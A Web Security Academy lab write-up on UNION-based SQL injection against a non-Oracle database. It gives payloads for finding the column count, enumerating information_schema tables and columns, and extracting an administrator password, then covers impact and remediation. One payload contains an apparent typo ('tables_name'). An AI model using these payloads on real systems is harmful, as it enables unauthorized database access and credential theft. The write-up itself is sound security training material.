# SQL Injection – Listing Database Contents (Non-Oracle)

## Lab Information

- **Platform:** PortSwigger Web Security Academy
- **Vulnerability:** SQL Injection
- **Lab:** Listing the Database Contents on Non-Oracle Databases
- **Difficulty:** Practitioner
- **Status:** Completed
- **Testing Tool:** Burp Suite Community Edition
- **Database Enumeration:** `information_schema`

**Official Lab:**  
https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

---

## 1. Objective

The objective of this lab was to exploit a SQL injection vulnerability to enumerate the database structure, identify the table containing user information, retrieve its column names, and extract administrator credentials.

The assessment involved:

1. Identifying the SQL injection vulnerability.
2. Determining the number of columns in the original query.
3. Identifying columns that accept string values.
4. Enumerating database tables using `information_schema.tables`.
5. Enumerating column names using `information_schema.columns`.
6. Extracting usernames and passwords from the identified table.
7. Using the extracted administrator credentials to log in and complete the lab.

---

## 2. Methodology and Exploitation

### Step 1: Initial Request

I selected a product category and intercepted the corresponding HTTP request using Burp Suite.

The request was sent to Burp Repeater for further testing.

**Evidence:**

![Initial Request](evidence/0.png)

### Step 2: Testing for SQL Injection

I inserted a single quotation mark (`'`) into the vulnerable parameter to check whether the application was vulnerable to SQL injection.

The application returned an HTTP 500 Internal Server Error, indicating that the input affected the backend query.

**Payload:**

```sql
'
```

**Evidence:**

![Single Quote Test](evidence/1.png)

### Step 3: Testing SQL Comment Syntax

Next, I used the SQL comment sequence to terminate the remaining part of the original query.

**Payload:**

```sql
'--
```

**Result:** HTTP 200 OK.

This indicated that the comment syntax successfully prevented the remaining query from causing the previous error.

**Evidence:**

![SQL Comment Test](evidence/2.png)

### Step 4: Determining the Number of Columns

I used UNION-based SQL injection to determine how many columns were returned by the original query.

First, I tested with one NULL value.

**Payload:**

```sql
' UNION SELECT NULL--
```

**Result:** HTTP 500 Internal Server Error.

I then tested with two NULL values.

**Payload:**

```sql
' UNION SELECT NULL, NULL--
```

**Result:** HTTP 200 OK.

This confirmed that the UNION query required two columns.

**Evidence:**

![One NULL Column](evidence/3.png)

![Two NULL Columns](evidence/4.png)

### Step 5: Identifying Columns That Accept String Values

After determining that the query returned two columns, I tested whether both columns accepted string data.

First column test:

```sql
' UNION SELECT 'a', NULL--
```

**Result:** HTTP 200 OK.

Second column test:

```sql
' UNION SELECT 'a', 'a'--
```

**Result:** HTTP 200 OK.

Both tests succeeded, indicating that both columns could accept string values.

**Evidence:**

![First Column String Test](evidence/5.png)

![Second Column String Test](evidence/6.png)

### Step 6: Enumerating Database Tables

I used the `information_schema.tables` system table to enumerate table names in the database.

**Payload as recorded during testing:**

```sql
' UNION SELECT NULL, tables_name FROM information_schema.tables--
```

The response revealed the following table name:

```text
users_pialwt
```

**Evidence:**

![Database Table Enumeration](evidence/7.png)

### Step 7: Enumerating Column Names

After identifying the `users_pialwt` table, I queried `information_schema.columns` to identify its column names.

**Payload:**

```sql
' UNION SELECT NULL, column_name FROM information_schema.columns WHERE table_name='users_pialwt'--
```

The response revealed two column names:

```text
username_tozszs
password_gggrmk
```

These columns contained the username and password information.

**Evidence:**

![Column Enumeration](evidence/8.png)

### Step 8: Extracting User Credentials

After identifying the table and its columns, I constructed a UNION query to retrieve the usernames and passwords.

**Payload:**

```sql
' UNION SELECT username_tozszs,password_gggrmk FROM users_pialwt--
```

The response revealed the administrator credentials:

```text
Username: administrator
Password: e1husa3va0ryxa4kg3ic
```

**Evidence:**

![Extracted Credentials](evidence/9.png)

### Step 9: Administrator Login

I opened the login page and entered the extracted administrator credentials.


**Evidence:**

![Administrator Login and Lab Completion](evidence/10.png)

### Step 10: Lab Completion

The application successfully authenticated me as the administrator, and the PortSwigger lab displayed the completion message.

![Administrator Login and Lab Completion](evidence/11.png)


---

## 3. Findings

| Finding | Result |
|---|---|
| SQL injection | Confirmed |
| Number of columns | 2 |
| String-compatible columns | Both columns |
| Enumerated table | `users_pialwt` |
| Username column | `username_tozszs` |
| Password column | `password_gggrmk` |
| Administrator credentials | Successfully retrieved |
| Administrator login | Successful |

## 4. Security Impact

An attacker who can exploit this vulnerability may be able to:

- Enumerate database tables and columns.
- Access sensitive information stored in the database.
- Retrieve usernames and password hashes or plaintext passwords, depending on how credentials are stored.
- Compromise user accounts using extracted credentials.
- Gain unauthorized access to privileged accounts, including administrator accounts.

The successful extraction and use of administrator credentials demonstrates a serious compromise of application confidentiality and account security.

## 5. Remediation

Recommended security measures include:

1. **Use parameterized queries:** Use prepared statements instead of dynamically constructing SQL queries with untrusted input.
2. **Validate input:** Apply appropriate input validation and allowlists.
3. **Apply least privilege:** Ensure the database account used by the application has only the permissions it requires.
4. **Protect credentials:** Store passwords using strong, salted password hashing algorithms such as Argon2id or bcrypt.
5. **Handle errors securely:** Avoid exposing database errors and internal implementation details to users.
6. **Perform security testing:** Regularly assess applications for SQL injection vulnerabilities.

## 6. Key Learning Outcomes

Through this lab, I practised:

- Identifying SQL injection vulnerabilities.
- Using UNION-based SQL injection.
- Determining the number of columns in a query.
- Identifying string-compatible columns.
- Enumerating database tables using `information_schema.tables`.
- Enumerating column names using `information_schema.columns`.
- Extracting data from database tables.
- Understanding the security impact of exposed database credentials.

## 7. Tools Used

- Burp Suite Community Edition
- Burp Proxy
- Burp Repeater
- PortSwigger Web Security Academy

## 8. References

- [PortSwigger – SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger – UNION Attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- [PortSwigger – Examining the Database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [OWASP – SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)

---

**Disclaimer:** This documentation is based on an intentionally vulnerable PortSwigger Web Security Academy lab. All testing was performed in an authorized training environment for educational purposes.
